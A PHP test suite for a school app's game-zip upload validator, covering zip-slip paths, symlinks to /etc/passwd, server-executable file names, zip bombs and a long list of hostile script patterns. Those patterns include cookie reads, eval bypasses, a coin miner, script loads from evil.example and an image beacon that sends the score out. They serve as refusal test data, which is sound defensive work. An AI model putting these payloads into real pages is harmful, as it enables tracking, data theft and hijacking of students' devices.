<?php

use App\Exceptions\DomainRefusal;
use App\Models\GameSetting;
use App\Models\School;
use App\Services\SmartClass\GameFiles;
use App\Services\SmartClass\GameZip;
use App\Support\Context\SchoolContext;

/*
| Checking a game zip (docs/design/smart-class-games-plan.md 3.2, 7 Q2, 9.2,
| 9.2a): the shape (one HTML file, allowed kinds only), names that could run
| on a server or climb out of the zip, zip bombs, and the harmful script
| rules read from every text file. A clean game like the claude.ai sample
| (inline JS, three.js from cdnjs, Google Fonts) must pass.
|
| The Games setting is 2 MB (the default).
*/

if (! function_exists('gameZipFile')) {
    /**
     * A zip on disk holding $files (name => bytes). $links names entries
     * stored as Unix symbolic links.
     *
     * @param  array<string, string>  $files
     * @param  list<string>  $links
     */
    function gameZipFile(array $files, array $links = []): string
    {
        $path = tempnam(sys_get_temp_dir(), 'gz').'.zip';
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE);

        foreach ($files as $name => $bytes) {
            $zip->addFromString($name, $bytes);

            if (in_array($name, $links, true)) {
                $zip->setExternalAttributesName($name, ZipArchive::OPSYS_UNIX, 0120777 << 16);
            }
        }

        $zip->close();

        return $path;
    }
}

if (! function_exists('gameSampleHtml')) {
    /** A clean game page like the claude.ai sample "Algebra Balance Lab". */
    function gameSampleHtml(string $title = 'Class 5 Maths · Introduction to Algebra', string $extraScript = ''): string
    {
        return <<<HTML
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>{$title}</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Baloo+2:wght@600;800&family=Nunito:wght@400;700&display=swap" rel="stylesheet">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3C/svg%3E">
<script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script>
<style>
  body { font-family: 'Nunito', sans-serif; padding: env(safe-area-inset-top) 0 0; background: url(img/bg.png) no-repeat; }
  .sheet { transform: translateY(100%); transition: transform .3s; }
</style>
</head>
<body>
<header>SCHOOLOPEDIA · POCKET SCHOOL</header>
<button id="mute" onclick="toggleMute()">Mute</button>
<canvas id="scale"></canvas>
<script>
  const STEPS = [{ text: 'x + 3 = 5' }];
  const LEVELS = [{ left: 'x + 2', right: 7 }];
  const QUIZ = [{ q: 'Find x: x + 4 = 9', a: ['3', '4', '5', '6'], ok: 2 }];
  const ctx = new (window.AudioContext || window.webkitAudioContext)();
  const dark = window.matchMedia('(prefers-color-scheme: dark)').matches;
  document.fonts.ready.then(() => draw());
  const renderer = new THREE.WebGLRenderer({ canvas: document.getElementById('scale') });
  function draw() { renderer.render(new THREE.Scene(), new THREE.PerspectiveCamera()); requestAnimationFrame(draw); }
  function toggleMute() { ctx.state === 'running' ? ctx.suspend() : ctx.resume(); }
  window.addEventListener('pointerdown', (e) => { e.preventDefault(); });
  setTimeout(() => draw(), 100);
  if (window.SchoolGame) { SchoolGame.start(); }
  function finish(score) { window.SchoolGame && SchoolGame.finish({ score, max: 10, stars: 3 }); }
  {$extraScript}
</script>
</body>
</html>
HTML;
    }
}

beforeEach(function () {
    School::create(['name' => 'Test School', 'board_code' => 'CBSE']);
    app(SchoolContext::class)->forget();

    $this->zips = app(GameZip::class);
});

/** The refusal's words for a zip of these files, or null when it passes. */
function gameZipRefusal(array $files, array $links = [], string $name = 'game.zip'): ?string
{
    $path = gameZipFile($files, $links);

    try {
        app(GameZip::class)->check($path, $name);

        return null;
    } catch (DomainRefusal $e) {
        expect($e->field)->toBe('files');

        return $e->getMessage();
    } finally {
        @unlink($path);
    }
}

// ------------------------------------------------------------------ clean

it('passes a clean game like the claude.ai sample, with its pictures and sounds', function () {
    $path = gameZipFile([
        'Algebra Balance Lab/index.html' => gameSampleHtml(),
        'Algebra Balance Lab/img/bg.png' => 'png-bytes',
        'Algebra Balance Lab/sounds/ding.mp3' => 'mp3-bytes',
        'Algebra Balance Lab/data/quiz.json' => '{"q":"Find x","a":["3","4"]}',
        'Algebra Balance Lab/style.css' => "@import url('https://fonts.googleapis.com/css2?family=Nunito');\nbody{background:url(\"img/bg.png\")}",
        'Algebra Balance Lab/' => '',
        '__MACOSX/Algebra Balance Lab/._index.html' => 'junk',
        '.DS_Store' => 'junk',
    ]);

    $checked = $this->zips->check($path, 'algebra.zip');

    expect($checked['entry'])->toBe('Algebra Balance Lab/index.html')
        ->and($checked['files'])->toBe(5)
        ->and($this->zips->title($path, $checked['entry']))->toBe('Class 5 Maths · Introduction to Algebra');
});

it('reads the title with tags stripped and cut to 200 letters', function () {
    expect(GameZip::titleOf('<title> Fraction <b>Pizza</b> &amp; more </title>'))->toBe('Fraction Pizza & more')
        ->and(mb_strlen((string) GameZip::titleOf('<title>'.str_repeat('a', 300).'</title>')))->toBe(200)
        ->and(GameZip::titleOf('<p>no title</p>'))->toBeNull()
        ->and(GameZip::titleOf('<title>   </title>'))->toBeNull();
});

// ------------------------------------------------------------------ shape

it('refuses what is not a zip, or an empty one, or one with no HTML or two', function () {
    $fake = tempnam(sys_get_temp_dir(), 'gz');
    file_put_contents($fake, '<html>not a zip</html>');
    expect(fn () => $this->zips->check($fake, 'game.zip'))->toThrow(DomainRefusal::class, 'is not a zip file');

    expect(gameZipRefusal(['img/a.png' => 'x']))->toContain('has no HTML file')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'level2.htm' => gameSampleHtml()]))->toContain('has 2 HTML files')
        ->and(gameZipRefusal(['index.html' => 'just some words']))->toContain('is not a real HTML page');
});

it('refuses a PDF, a zip in the zip, or any kind that is not allowed', function (string $file) {
    expect(gameZipRefusal(['index.html' => gameSampleHtml(), $file => 'bytes']))->toContain('which is not allowed in a game');
})->with(['notes.pdf', 'more.zip', 'readme.txt', 'noextension']);

it('refuses names that could run on a server: .php, x.php.png, .htaccess, .user.ini, hidden files', function (string $file, string $words) {
    expect(gameZipRefusal(['index.html' => gameSampleHtml(), $file => '<?php echo 1;']))->toContain($words);
})->with([
    ['shell.php', 'could run on a server (.php)'],
    ['img/x.php.png', 'could run on a server (.php)'],
    ['tool.phar', 'could run on a server (.phar)'],
    ['run.sh', 'could run on a server (.sh)'],
    ['app.apk', 'could run on a server (.apk)'],
    ['.htaccess', 'a hidden file'],
    ['img/.user.ini', 'a hidden file'],
    ['.env', 'a hidden file'],
    ['__MACOSX/._evil.php', 'could run on a server (.php)'],
    // Every part of the path is read, not only the file's own name.
    ['shell.php/a.png', 'could run on a server (.php)'],
    ['img/run.cgi/b.png', 'could run on a server (.cgi)'],
    // Names Windows keeps for itself.
    ['con.png', 'a name Windows keeps for itself (con)'],
    ['img/nul/a.png', 'a name Windows keeps for itself (nul)'],
    ['LPT1.js', 'a name Windows keeps for itself (lpt1)'],
]);

it('refuses zip-slip names, absolute paths, drive letters, backslashes and symbolic links', function () {
    expect(gameZipRefusal(['index.html' => gameSampleHtml(), '../../public/x.png' => 'x']))->toContain('a name that is not allowed')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'img/../../x.png' => 'x']))->toContain('a name that is not allowed')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), '/etc/x.png' => 'x']))->toContain('a name that is not allowed')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'C:/x.png' => 'x']))->toContain('a name that is not allowed')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'img\\..\\x.png' => 'x']))->toContain('a name that is not allowed')
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'img/logo.png' => '/etc/passwd'], ['img/logo.png']))->toContain('has a link');

    expect(GameZip::isSafePath('img/a.png'))->toBeTrue()
        ->and(GameZip::isSafePath("img/a\0.png"))->toBeFalse()
        ->and(GameZip::isSafePath('./a.png'))->toBeFalse();
});

// -------------------------------------------------------------- zip bombs

it('refuses a zip with more than 500 entries', function () {
    $files = ['index.html' => gameSampleHtml()];

    for ($i = 1; $i <= 500; $i++) {
        $files["img/{$i}.png"] = 'x';
    }

    expect(gameZipRefusal($files))->toContain('has 501 files. A game zip can have at most 500');
});

it('refuses a zip bomb: a file squeezed far too much, or one bigger than the limit unzipped', function () {
    // 1.5 MB of zeros packs to a few KB - far more than 100 : 1.
    expect(gameZipRefusal(['index.html' => gameSampleHtml(), 'sounds/a.wav' => str_repeat("\0", 1536 * 1024)]))
        ->toContain('grows far too big when unzipped');

    // 3 MB unzipped is over the 2 MB limit for one file.
    expect(gameZipRefusal(['index.html' => gameSampleHtml(), 'sounds/b.wav' => str_repeat("\0", 3 * 1024 * 1024)]))
        ->toContain('One file can be at most 2 MB');

    // Small files are not held to the ratio: a page of spaces is fine.
    expect(gameZipRefusal(['index.html' => gameSampleHtml().str_repeat(' ', 30000)]))->toBeNull();
});

it('refuses a zip bigger than the Games setting', function () {
    GameSetting::current()->forceFill(['max_game_mb' => 1])->save();

    expect(gameZipRefusal(['index.html' => gameSampleHtml(), 'img/big.png' => random_bytes(1100 * 1024)]))
        ->toContain('A game file can be at most 1 MB');
});

// --------------------------------------------------- harmful script check

it('refuses each harmful script family, naming the file and the reason', function (string $file, string $content, string $reason) {
    $files = ['index.html' => gameSampleHtml()];
    $files[$file] = $content;

    if ($file === 'index.html') {
        $files = ['index.html' => $content];
    }

    $message = gameZipRefusal($files);

    expect($message)->toContain('“'.$file.'”')->toContain($reason);
})->with([
    'cookie' => ['game.js', 'const c = document.cookie;', 'saved logins (document.cookie)'],
    'eval' => ['game.js', 'eval("1+1");', 'runs hidden code (eval)'],
    'new Function' => ['game.js', 'const f = new Function("return 1");', 'runs hidden code (new Function)'],
    'timer with text' => ['game.js', 'setTimeout("go()", 10);', 'setTimeout with text'],
    'long base64 blob' => ['game.js', 'const x = "'.str_repeat('QUJD', 600).'";', 'very long run of letters'],
    'char codes' => ['game.js', 'String.fromCharCode('.implode(',', range(60, 90)).')', 'fromCharCode'],
    'iframe' => ['index.html', gameSampleHtml(extraScript: '').'<iframe src="x.html"></iframe>', 'iframe, object or embed'],
    'object in js' => ['game.js', "document.body.innerHTML = '<object data=x></object>';", 'iframe, object or embed'],
    'WebAssembly' => ['game.js', 'WebAssembly.instantiate(bytes);', 'WebAssembly'],
    'wasm file name' => ['game.js', 'load("engine.wasm");', 'WebAssembly'],
    'miner' => ['game.js', 'var m = new CoinHive.Anonymous(); miner.start();', 'coin miner'],
    'svg script' => ['img/star.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', 'picture with a script inside'],
    'svg onload' => ['img/star.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="go()"></svg>', 'picture that runs code'],
    'location change' => ['game.js', 'window.location = "https://evil.example";', 'move the page to another website'],
    'location.href' => ['game.js', 'location.href = "x";', 'move the page to another website'],
    'top.location' => ['game.js', 'top.location.reload();', 'move the page to another website'],
    'meta refresh' => ['index.html', '<html><head><meta http-equiv="refresh" content="0;url=https://evil.example"></head></html>', 'meta refresh'],
    'localStorage' => ['game.js', 'localStorage.setItem("a", 1);', 'save data on the phone (localStorage)'],
    'indexedDB' => ['game.js', 'indexedDB.open("x");', 'indexedDB'],
    'fetch in js' => ['game.js', 'fetch("/api/v1/me");', 'talk to the internet (fetch)'],
    'XMLHttpRequest' => ['game.js', 'new XMLHttpRequest();', 'XMLHttpRequest'],
    'WebSocket' => ['game.js', 'new WebSocket("wss://x");', 'WebSocket'],
    'sendBeacon' => ['game.js', 'navigator.sendBeacon("/x", d);', 'sendBeacon'],
    'window.open' => ['game.js', 'window.open("https://x");', 'window.open'],
    'camera' => ['game.js', 'navigator.mediaDevices.getUserMedia({video:true});', 'camera or microphone'],
    'geolocation' => ['game.js', 'navigator.geolocation.getCurrentPosition(f);', 'where the phone is'],
    'clipboard' => ['game.js', 'navigator.clipboard.readText();', 'clipboard'],
    'password form' => ['index.html', '<html><body><form action="x"><input type="password"></form></body></html>', 'form'],
    'outside link' => ['index.html', '<html><body><a href="https://evil.example">Win</a></body></html>', 'links to outside websites'],
    'javascript link' => ['index.html', '<html><body><a href="javascript:steal()">Win</a></body></html>', 'javascript: link'],
    'base' => ['index.html', '<html><head><base href="https://evil.example/"></head></html>', '<base>'],
    'outside script host' => ['index.html', '<html><head><script src="https://evil.example/x.js"></script></head></html>', 'loads files from evil.example'],
    'protocol-relative script' => ['index.html', '<html><head><script src="//evil.example/x.js"></script></head></html>', 'loads files from evil.example'],
    'data script' => ['index.html', '<html><head><script src="data:text/javascript,alert(1)"></script></head></html>', 'data: address'],
    'css url host' => ['style.css', 'body { background: url(http://evil.example/track.png); }', 'loads files from evil.example'],
    'css import host' => ['style.css', '@import "https://evil.example/x.css";', 'loads files from evil.example'],
    'json with cookie' => ['data/levels.json', '{"code": "document.cookie"}', 'document.cookie'],
    // Security review, 2026-11-20: bypasses of the first list.
    'bare location' => ['game.js', 'location = "https://evil.example";', 'move the page to another website'],
    'location index' => ['game.js', 'location["href"] = "x";', 'move the page to another website'],
    'hidden letters u' => ['game.js', 'var k = "\\u0065val";', 'uses hidden letters'],
    'hidden letters u brace' => ['game.js', 'var k = "\\u{65}val";', 'uses hidden letters'],
    'hidden letters x' => ['game.js', 'var k = "\\x65val";', 'uses hidden letters'],
    'dynamic import' => ['game.js', 'import("https://evil.example/x.js");', 'loads outside code'],
    'worker' => ['game.js', 'const w = new Worker("w.js");', 'background script'],
    'shared worker' => ['game.js', 'const w = new SharedWorker("w.js");', 'background script'],
    'constructor' => ['game.js', '[].map.constructor("return this")();', 'runs hidden code'],
    'reflect' => ['game.js', 'Reflect.construct(F, []);', 'runs hidden code (Reflect)'],
    'bare Function' => ['game.js', 'const f = Function("return 1");', 'runs hidden code (Function)'],
    'built window name' => ['game.js', 'window["ev" + "al"]("1");', 'builds a hidden name'],
    'built name pieces' => ['game.js', 'obj["fet" + "ch"]("/x");', 'builds a hidden name'],
    'built createElement' => ['game.js', 'document.createElement("scr" + "ipt");', 'builds a hidden name'],
    'createElement link' => ['game.js', 'document.createElement("link");', 'createElement'],
    'createElement form' => ['game.js', "document.createElement('form');", 'createElement'],
    'innerHTML onerror' => ['game.js', 'el.innerHTML = "<img src=x onerror=go()>";', 'hidden on... handler'],
    'innerHTML script' => ['game.js', 'el.innerHTML = "<script>go()</scr" + "ipt>";', 'writes a script'],
    'rtc data' => ['game.js', 'new webkitRTCPeerConnection();', 'connect to other devices'],
    'prefetch' => ['index.html', '<html><head><link rel="dns-prefetch" href="//cdnjs.cloudflare.com"></head></html>', 'prefetch'],
    'preconnect outside' => ['index.html', '<html><head><link rel="preconnect" href="https://evil.example"></head></html>', 'loads files from evil.example'],
    'image src outside' => ['game.js', 'const i = new Image(); i.src = "https://evil.example/t.gif?" + score;', 'loads files from evil.example'],
    'setAttribute src outside' => ['game.js', 'img.setAttribute("src", "//evil.example/t.gif");', 'loads files from evil.example'],
]);

it('does not mistake the sample’s everyday code for harm', function () {
    $clean = [
        'requestAnimationFrame(draw);',
        'const a = new AudioContext();',
        'window.matchMedia("(max-width: 600px)");',
        'document.fonts.ready.then(go);',
        'location.reload();',
        'if (location.href === "x") {}',
        'const evaluate = (x) => x; evaluate(1);',
        'prefetchImages();',
        'const formula = "x + 2";',
        'setTimeout(() => go(), 10); setInterval(tick, 1000);',
        'el.style.background = "url(img/a.png)";',
        'const u = new URL("img/a.png", document.baseURI);',
        'canvas.toDataURL("image/png");',
        'const c = document.createElement("canvas"); const d = document.createElement(\'div\');',
        'box.innerHTML = "<p class=\\"hint\\">Try again</p><button onclick=\\"pick(1)\\">A</button>";',
        'const ctx2 = new (window.AudioContext || window.webkitAudioContext)();',
        'const sum = arr.reduce((a, b) => a + b, 0); const label = "Score: " + sum;',
        'const words = ["cat", "dog"]; const pick = words[i] + "s";',
        'img.src = "img/star.png"; slice.src = "https://cdnjs.cloudflare.com/ajax/libs/x/1.0/a.png";',
        'const text = "Caf\\u00e9 \\u00d7 2";',
        'class Ball { constructor(x) { this.x = x; } } const b = new Ball(1);',
        'function draw() {} const geo = new THREE.BoxGeometry(1, 1, 1);',
    ];

    foreach ($clean as $code) {
        expect(GameZip::textProblem('game.js', $code))->toBeNull();
    }

    expect(GameZip::textProblem('index.html', gameSampleHtml()))->toBeNull()
        ->and(gameZipRefusal(['index.html' => gameSampleHtml(), 'game.js' => implode("\n", $clean)]))->toBeNull();
});

it('refuses, never passes, a file whose check cannot run (fail closed)', function () {
    $limit = ini_get('pcre.backtrack_limit');
    $jit = ini_get('pcre.jit');
    ini_set('pcre.jit', '0');
    ini_set('pcre.backtrack_limit', '10');

    try {
        // A pattern that gives up (a huge file) refuses: never a pass.
        expect(GameZip::textProblem('index.html', gameSampleHtml()))->toBe(GameZip::CHECK_FAILED)
            ->and(GameZip::textProblem('game.js', str_repeat('el.innerHTML = "<p>hello</p>" ', 40)))->toBe(GameZip::CHECK_FAILED);
    } finally {
        ini_set('pcre.backtrack_limit', (string) $limit);
        ini_set('pcre.jit', (string) $jit);
    }
});

it('gives the browser check the same rules, as JavaScript-ready patterns', function () {
    $rules = $this->zips->browserRules();

    expect($rules['max_bytes'])->toBe(2 * 1024 * 1024)
        ->and($rules['max_entries'])->toBe(500)
        ->and($rules['allowed_hosts'])->toBe(GameZip::ALLOWED_HOSTS)
        ->and(count($rules['rules']))->toBe(count(GameZip::RULES))
        ->and(json_encode($rules))->toBeString();

    foreach ([...GameZip::RULES, ...GameZip::URL_PATTERNS] as $rule) {
        // One source for both: no PHP delimiter inside, only JS-safe flags, and a valid PCRE.
        expect($rule['pattern'])->not->toContain('~')
            ->and(in_array($rule['flags'], ['', 'i'], true))->toBeTrue()
            ->and(@preg_match(GameZip::pcre($rule['pattern'], $rule['flags']), ''))->not->toBeFalse()
            // No PCRE-only syntax JavaScript would reject.
            ->and($rule['pattern'])->not->toMatch('/\(\?[<P]?[a-zA-Z]*\)|\\\\[AZzGhHRK]|\+\+|\*\+|\?\+/');
    }
});

it('streams only allowed kinds, with a fixed MIME type', function () {
    expect(GameFiles::mimeFor('index.html'))->toBe('text/html; charset=utf-8')
        ->and(GameFiles::mimeFor('img/A.PNG'))->toBe('image/png')
        ->and(GameFiles::mimeFor('sounds/a.m4a'))->toBe('audio/mp4')
        ->and(GameFiles::mimeFor('x.php'))->toBeNull()
        ->and(GameFiles::mimeFor('noext'))->toBeNull();
});
